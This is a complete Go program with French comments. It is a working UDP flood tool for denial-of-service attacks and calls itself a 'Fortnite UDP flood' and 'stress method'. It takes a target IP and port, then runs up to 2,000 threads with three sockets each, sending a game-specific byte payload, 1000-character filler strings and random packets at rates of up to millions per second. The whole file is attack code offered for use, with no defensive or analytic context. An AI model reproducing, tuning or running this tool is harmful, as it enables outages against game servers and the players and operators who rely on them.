package main

import (
	"fmt"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"
)

// Payload Fortnite spécifique
var fortnitePayload = []byte{
	0x00, 0x02, 0xf1, 0x26, 0x01, 0x26, 0xf0, 0x90, 0xa6, 0xf0,
	0x26, 0x57, 0x4e, 0xac, 0xa0, 0xec, 0xf8, 0x68, 0xe4, 0x8d, 0x21,
}

// Messages de surcharge (1000 caractères chacun)
var overloadMessages = []string{
	strings.Repeat("A", 1000), strings.Repeat("B", 1000), strings.Repeat("C", 1000),
	strings.Repeat("D", 1000), strings.Repeat("E", 1000), strings.Repeat("F", 1000),
	strings.Repeat("G", 1000), strings.Repeat("H", 1000), strings.Repeat("I", 1000),
	strings.Repeat("J", 1000), strings.Repeat("K", 1000), strings.Repeat("L", 1000),
	strings.Repeat("M", 1000), strings.Repeat("N", 1000), strings.Repeat("O", 1000),
	strings.Repeat("P", 1000), strings.Repeat("Q", 1000), strings.Repeat("R", 1000),
	strings.Repeat("S", 1000), strings.Repeat("T", 1000), strings.Repeat("U", 1000),
	strings.Repeat("V", 1000), strings.Repeat("W", 1000), strings.Repeat("X", 1000),
	strings.Repeat("Y", 1000), strings.Repeat("Z", 1000),
}

// Statistiques globales
type Stats struct {
	mu            sync.Mutex
	totalPackets  int64
	startTime     time.Time
}

func (s *Stats) increment(count int64) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.totalPackets += count
}

func (s *Stats) getStats() (int64, float64) {
	s.mu.Lock()
	defer s.mu.Unlock()
	elapsed := time.Since(s.startTime).Seconds()
	rate := float64(s.totalPackets) / elapsed
	return s.totalPackets, rate
}

// Fonction d'attaque pour un thread
func attackThread(threadID int, target string, port int, duration int, pps int, stats *Stats, wg *sync.WaitGroup) {
	defer wg.Done()

	// Créer une connexion UDP
	addr := fmt.Sprintf("%s:%d", target, port)
	conn, err := net.Dial("udp", addr)
	if err != nil {
		fmt.Printf("❌ Thread %d: Erreur connexion UDP: %v\n", threadID, err)
		return
	}
	defer conn.Close()

	// OPTIMISATION EXTREME: Connexions multiples pour plus de paquets
	conn2, err2 := net.Dial("udp", addr)
	if err2 == nil {
		defer conn2.Close()
	}
	
	conn3, err3 := net.Dial("udp", addr)
	if err3 == nil {
		defer conn3.Close()
	}

	fmt.Printf("[ROCKET] Thread %d démarré\n", threadID)

	endTime := time.Now().Add(time.Duration(duration) * time.Second)
	threadPackets := int64(0)
	startTime := time.Now()

	// OPTIMISATION ULTRA: Multiplicateur PPS pour plus de puissance
	ppsMultiplier := 200  // 200x plus de paquets par seconde ! (4x plus qu'avant !)
	packetsPerCycle := pps * ppsMultiplier / 5  // Divisé par 5 au lieu de 10 pour encore plus !

	// Boucle d'attaque ULTRA-OPTIMISÉE
	for time.Now().Before(endTime) {
		// Envoi du payload principal Fortnite - OPTIMISÉ
		for i := 0; i < packetsPerCycle; i++ {
			// Connexion principale
			_, err := conn.Write(fortnitePayload)
			if err == nil {
				threadPackets++
				stats.increment(1)
			}
			
			// OPTIMISATION EXTREME: Connexions multiples
			if err2 == nil {
				conn2.Write(fortnitePayload)
				threadPackets++
				stats.increment(1)
			}
			
			if err3 == nil {
				conn3.Write(fortnitePayload)
				threadPackets++
				stats.increment(1)
			}
			
			// Log détaillé des paquets Fortnite
			if threadPackets%1000 == 0 {
				fmt.Printf("[GAME] Thread %d: Paquet Fortnite #%d envoyé | Taille: %d bytes\n", 
					threadID, threadPackets, len(fortnitePayload))
			}

			// Envoi des messages de surcharge - OPTIMISÉ AVEC CONNEXIONS MULTIPLES
			for msgIndex, msg := range overloadMessages {
				// Connexion principale
				conn.Write([]byte(msg))
				threadPackets++
				stats.increment(1)
				
				// Connexions multiples
				if err2 == nil {
					conn2.Write([]byte(msg))
					threadPackets++
					stats.increment(1)
				}
				
				if err3 == nil {
					conn3.Write([]byte(msg))
					threadPackets++
					stats.increment(1)
				}
				
				// Log des messages de surcharge
				if threadPackets%2000 == 0 {
					fmt.Printf("[EXPLOSION] Thread %d: Message surcharge %c envoyé | Taille: %d bytes | Total: %d\n", 
						threadID, 'A'+msgIndex, len(msg), threadPackets)
				}

				// Envoi de paquets aléatoires pour surcharge - OPTIMISÉ AVEC CONNEXIONS MULTIPLES
				randomPayload := make([]byte, 500)
				for j := range randomPayload {
					randomPayload[j] = byte(threadID + j + i)
				}
				
				// Connexion principale
				conn.Write(randomPayload)
				threadPackets++
				stats.increment(1)
				
				// Connexions multiples
				if err2 == nil {
					conn2.Write(randomPayload)
					threadPackets++
					stats.increment(1)
				}
				
				if err3 == nil {
					conn3.Write(randomPayload)
					threadPackets++
					stats.increment(1)
				}
				
				// Log des paquets aléatoires
				if threadPackets%3000 == 0 {
					fmt.Printf("[DICE] Thread %d: Paquet aléatoire envoyé | Taille: %d bytes | Total: %d\n", 
						threadID, len(randomPayload), threadPackets)
				}
			}
		}

		// Log des statistiques du thread
		if threadPackets%5000 == 0 {
			elapsed := time.Since(startTime).Seconds()
			rate := float64(threadPackets) / elapsed
			fmt.Printf("[CHART] Thread %d: %d paquets | Taux: %.1f pkt/s | Temps écoulé: %.1fs\n", 
				threadID, threadPackets, rate, elapsed)
		}
		
		// Log détaillé des paquets envoyés (tous les 1000 paquets)
		if threadPackets%1000 == 0 {
			fmt.Printf("[ROCKET] Thread %d: PROGRESSION - %d paquets envoyés | Durée restante: %.1fs\n", 
				threadID, threadPackets, time.Until(endTime).Seconds())
		}

		// OPTIMISATION ULTRA: Délai ultra-court pour maximum de paquets
		time.Sleep(time.Nanosecond * 100)  // 100 nanosecondes au lieu de 1 microseconde !
		
		// OPTIMISATION EXTREME: Envoi en batch pour plus de paquets
		if threadPackets%10000 == 0 {
			// Envoi massif de paquets supplémentaires AVEC CONNEXIONS MULTIPLES
			for batch := 0; batch < 1000; batch++ {
				// Connexion principale
				conn.Write(fortnitePayload)
				threadPackets++
				stats.increment(1)
				
				// Connexions multiples
				if err2 == nil {
					conn2.Write(fortnitePayload)
					threadPackets++
					stats.increment(1)
				}
				
				if err3 == nil {
					conn3.Write(fortnitePayload)
					threadPackets++
					stats.increment(1)
				}
			}
		}
	}

	fmt.Printf("[OK] Thread %d terminé - %d paquets envoyés\n", threadID, threadPackets)
}

// Fonction principale d'attaque Fortnite
func fortniteAttack(target string, port int, duration int, threads int, pps int) {
	fmt.Printf("[FIRE] FORTNITE UDP FLOOD - Target: %s:%d\n", target, port)
	fmt.Printf("[CLOCK] Durée: %d secondes\n", duration)
	fmt.Printf("[THREAD] Threads: %d\n", threads)
	fmt.Printf("[PACKET] PPS: %d\n", pps)
	fmt.Printf("[TIME] Démarrage: %s\n", time.Now().Format("15:04:05"))
	
	// Informations détaillées sur les paquets
	fmt.Printf("[PACKET] PAYLOAD FORTNITE: %d bytes\n", len(fortnitePayload))
	fmt.Printf("[EXPLOSION] MESSAGES SURCHARGE: %d types (A-Z x1000 chars)\n", len(overloadMessages))
	fmt.Printf("[DICE] PAQUETS ALÉATOIRES: 500 bytes par paquet\n")
	fmt.Printf("[CHART] TOTAL PPS THÉORIQUE: %d paquets/seconde\n", pps*threads)
	fmt.Printf("[ROCKET] OPTIMISATION ULTRA: 200x multiplicateur PPS activé !\n")
	fmt.Printf("[FIRE] PUISSANCE MAXIMALE: %d paquets/seconde théoriques !\n", pps*threads*200)
	fmt.Printf("[EXPLOSION] OPTIMISATION EXTREME: Envoi en batch + délais nanosecondes !\n")
	fmt.Printf("%s\n", strings.Repeat("=", 60))

	stats := &Stats{startTime: time.Now()}
	var wg sync.WaitGroup

	// Démarrer tous les threads
	for i := 1; i <= threads; i++ {
		wg.Add(1)
		go attackThread(i, target, port, duration, pps, stats, &wg)
	}
	
	// Goroutine pour afficher les statistiques en temps réel
	go func() {
		ticker := time.NewTicker(1 * time.Second)  // Plus fréquent: toutes les secondes !
		defer ticker.Stop()
		
		for {
			select {
			case <-ticker.C:
				totalPackets, currentRate := stats.getStats()
				elapsed := time.Since(stats.startTime).Seconds()
				remaining := float64(duration) - elapsed
				
				if remaining > 0 {
					fmt.Printf("[CHART] STATS GLOBALES: %d paquets | %.1f pkt/s | Restant: %.1fs\n", 
						totalPackets, currentRate, remaining)
				}
			}
		}
	}()

	// Attendre la fin de tous les threads
	wg.Wait()

	// Statistiques finales
	totalPackets, finalRate := stats.getStats()
	totalTime := time.Since(stats.startTime).Seconds()

	fmt.Printf("\n[TARGET] FORTNITE ATTACK TERMINÉ\n")
	fmt.Printf("[CHART] Total paquets envoyés: %d\n", totalPackets)
	fmt.Printf("[CLOCK] Temps total: %.1f secondes\n", totalTime)
	fmt.Printf("[ROCKET] Taux moyen: %.1f paquets/seconde\n", finalRate)
	fmt.Printf("[TIME] Fin: %s\n", time.Now().Format("15:04:05"))
}

// Fonction pour afficher l'aide
func showHelp() {
	fmt.Println("[GAME] FORTNITE UDP STRESS METHOD - VERSION EXTREME ULTRA-OPTIMISÉE")
	fmt.Println(strings.Repeat("=", 50))
	fmt.Println("Usage: ./udp_fortnite <ip> <port> <duration> [threads] [pps]")
	fmt.Println("Exemple: ./udp_fortnite 192.168.1.1 80 60 100 500000")
	fmt.Println("")
	fmt.Println("Paramètres:")
	fmt.Println("  ip        - Adresse IP cible")
	fmt.Println("  port      - Port cible (1-65535)")
	fmt.Println("  duration  - Durée en secondes")
	fmt.Println("  threads   - Nombre de threads (défaut: 100)")
	fmt.Println("  pps       - Paquets par seconde (défaut: 500,000)")
	fmt.Println("")
	fmt.Println("Méthodes incluses:")
	fmt.Println("  - Payload Fortnite spécifique")
	fmt.Println("  - Messages de surcharge (A-Z x1000)")
	fmt.Println("  - Paquets aléatoires")
	fmt.Println("  - Multi-threading EXTREME (100 threads par défaut)")
	fmt.Println("  - PPS EXTREME (500,000 par défaut)")
	fmt.Println("  - Multiplicateur 200x PPS activé")
	fmt.Println("  - Délais nanosecondes (100ns)")
	fmt.Println("  - Envoi en batch massif (1000 paquets supplémentaires)")
	fmt.Println("  - Statistiques en temps réel")
	fmt.Println("  - Logs détaillés des paquets envoyés")
	fmt.Println("  - OPTIMISATION EXTREME pour MAXIMUM de paquets !")
}

func main() {
	args := os.Args[1:]

	// Vérifier les arguments
	if len(args) < 3 {
		showHelp()
		os.Exit(1)
	}

	// Parser les arguments
	target := args[0]
	
	port, err := strconv.Atoi(args[1])
	if err != nil || port < 1 || port > 65535 {
		fmt.Printf("❌ Port invalide: %s (doit être entre 1 et 65535)\n", args[1])
		os.Exit(1)
	}

	duration, err := strconv.Atoi(args[2])
	if err != nil || duration < 1 {
		fmt.Printf("❌ Durée invalide: %s (doit être > 0)\n", args[2])
		os.Exit(1)
	}

	// Valeurs par défaut
	threads := 100  // Augmenté de 50 à 100 threads ! (2x plus !)
	pps := 500000   // Augmenté de 100,000 à 500,000 PPS ! (5x plus !)

	// Parser les arguments optionnels
	if len(args) > 3 {
		if t, err := strconv.Atoi(args[3]); err == nil && t > 0 {
			threads = t
		}
	}

	if len(args) > 4 {
		if p, err := strconv.Atoi(args[4]); err == nil && p > 0 {
			pps = p
		}
	}

	// Validation finale
	if threads > 2000 {  // Augmenté à 2000 threads !
		fmt.Println("⚠️  Nombre de threads trop élevé, limité à 2000")
		threads = 2000
	}

	if pps > 50000000 {  // Augmenté à 50 millions de PPS !
		fmt.Println("⚠️  PPS trop élevé, limité à 50,000,000")
		pps = 50000000
	}

	// Démarrer l'attaque
	fmt.Println("[GAME] FORTNITE UDP STRESS METHOD - VERSION EXTREME ULTRA-OPTIMISÉE")
	fmt.Println(strings.Repeat("=", 50))

	// Test de connexion initial
	fmt.Printf("[SEARCH] Test de connexion vers %s:%d...\n", target, port)
	testConn, err := net.DialTimeout("udp", fmt.Sprintf("%s:%d", target, port), 5*time.Second)
	if err != nil {
		fmt.Printf("[WARNING] Impossible de se connecter à %s:%d - %v\n", target, port, err)
		fmt.Println("[LIGHTBULB] L'attaque continuera mais pourrait échouer")
	} else {
		testConn.Close()
		fmt.Printf("[OK] Connexion test réussie vers %s:%d\n", target, port)
	}

	// Démarrer l'attaque
	fortniteAttack(target, port, duration, threads, pps)
}
